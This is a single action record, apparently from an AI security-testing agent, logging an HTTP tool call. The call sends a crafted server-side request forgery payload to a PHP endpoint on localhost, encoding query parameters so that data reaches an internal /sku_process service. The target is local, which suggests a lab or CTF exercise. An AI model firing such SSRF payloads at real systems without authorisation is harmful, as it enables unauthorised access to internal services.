# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, try to send POST data to /sku_process via SSRF by encoding the body in the URL query string since the original POST body is not forwarded","directly_call_identifier":"reassess_ssrf_sku_process_post_data","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fsku%3Dtest123%26name%3Dtest%26description%3Dtest","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

